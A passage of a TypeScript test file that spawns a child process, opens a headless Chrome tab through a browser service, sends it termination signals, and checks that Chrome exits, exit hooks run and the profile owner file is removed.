// of them, and it kills a child that doesn't tell it the signal arrived.) It passes on SIGTERM and
// SIGINT only.
const signalNumber = { SIGHUP: 1, SIGINT: 2, SIGTERM: 15 } as const;
for (const [by, sigs] of [["node", ["SIGTERM", "SIGINT", "SIGHUP"]], ["tsx", ["SIGTERM", "SIGINT"]]] as const) for (const sig of sigs) {
  test(`a real Chrome: a process started by ${by} and sent ${sig} takes its Chrome with it, and its other exit hooks are run`, { skip: NO_CHROME || process.platform === "win32", timeout: 90_000 }, async () => {
    // Another process that opens a tab and then waits, with an exit hook of its own (as the
    // scheduler, the terminals and the error log have) and nothing that sees to the signal. (For
    // SIGINT it sees to the first, as a headless run does for its first Ctrl+C: that one is its
    // own, and Chrome stays.)
    const dir = mkdtempSync(join(tmpdir(), "mae-browser-signal-"));
    const from = (...path: string[]) => JSON.stringify(pathToFileURL(join(REPO, "src", ...path)).href);
    writeFileSync(join(dir, "run.mts"), `
      import { readFileSync, writeFileSync } from "node:fs";
      process.once("exit", (code) => writeFileSync("exit-hook-ran", String(code)));
      ${sig === "SIGINT" ? `const { takesSignal } = await import(${from("utils", "signals.ts")});
      const first = takesSignal("SIGINT");
      process.once("SIGINT", () => { first(); process.stdout.write("\\nheard\\n"); });` : ""}
      const b = await import(${from("services", "browser", "browser.service.ts")});
      await b.openTab("about:blank");
      process.stdout.write(readFileSync("camp/browser/profile.owner.json", "utf8") + "\\n");
      setInterval(() => {}, 1000);`);
    const tsx = join(REPO, "node_modules", "tsx", "dist");
    const child = spawn(process.execPath, by === "tsx" ? [join(tsx, "cli.mjs"), "run.mts"] : ["--import", pathToFileURL(join(tsx, "loader.mjs")).href, "run.mts"], { cwd: dir, stdio: ["ignore", "pipe", "pipe"] });
    let out = "", err = "";
    child.stdout.on("data", (d) => { out += d; });
    child.stderr.on("data", (d) => { err += d; });
    const ended = new Promise<[number | null, string | null]>((ok) => child.once("exit", (code, signal) => ok([code, signal])));
    let chromePid = 0, itsPid = 0;
    try {
      await until(`its Chrome to start (${err})`, () => out.includes("}\n") || child.exitCode !== null, 40_000);
      const owner = JSON.parse(out.split("\n")[0]) as { pid: number; chrome: number };
      chromePid = owner.chrome;
      itsPid = owner.pid; // (under tsx, the process tsx started: not the one that's sent the signal here)
      assert.equal(alive(chromePid), true);
      if (sig === "SIGINT") {
        child.kill(sig);
        await until("its own listener to hear the first", () => out.includes("heard"));
        await sleep(300);
        assert.equal(alive(chromePid), true, "the first was its listener's: Chrome stays");
        assert.equal(child.exitCode, null);
        assert.equal(existsSync(join(dir, "exit-hook-ran")), false);
      }
      child.kill(sig);
      const code = 128 + signalNumber[sig];
      assert.deepEqual(await ended, [code, null], "it ends as a process does that exits on the signal");
      await until("its Chrome to end", () => !alive(chromePid), 8000);
      assert.equal(existsSync(join(dir, "exit-hook-ran")) && readFileSync(join(dir, "exit-hook-ran"), "utf8"), String(code), "and its other exit hooks were run");
      assert.equal(existsSync(join(dir, "camp", "browser", "profile.owner.json")), false, "and it left the profile nobody's");
    } finally {
      child.kill("SIGKILL");
      if (itsPid && alive(itsPid)) process.kill(itsPid, "SIGKILL");
      if (chromePid && alive(chromePid)) process.kill(chromePid, "SIGKILL");
    }
  });
}
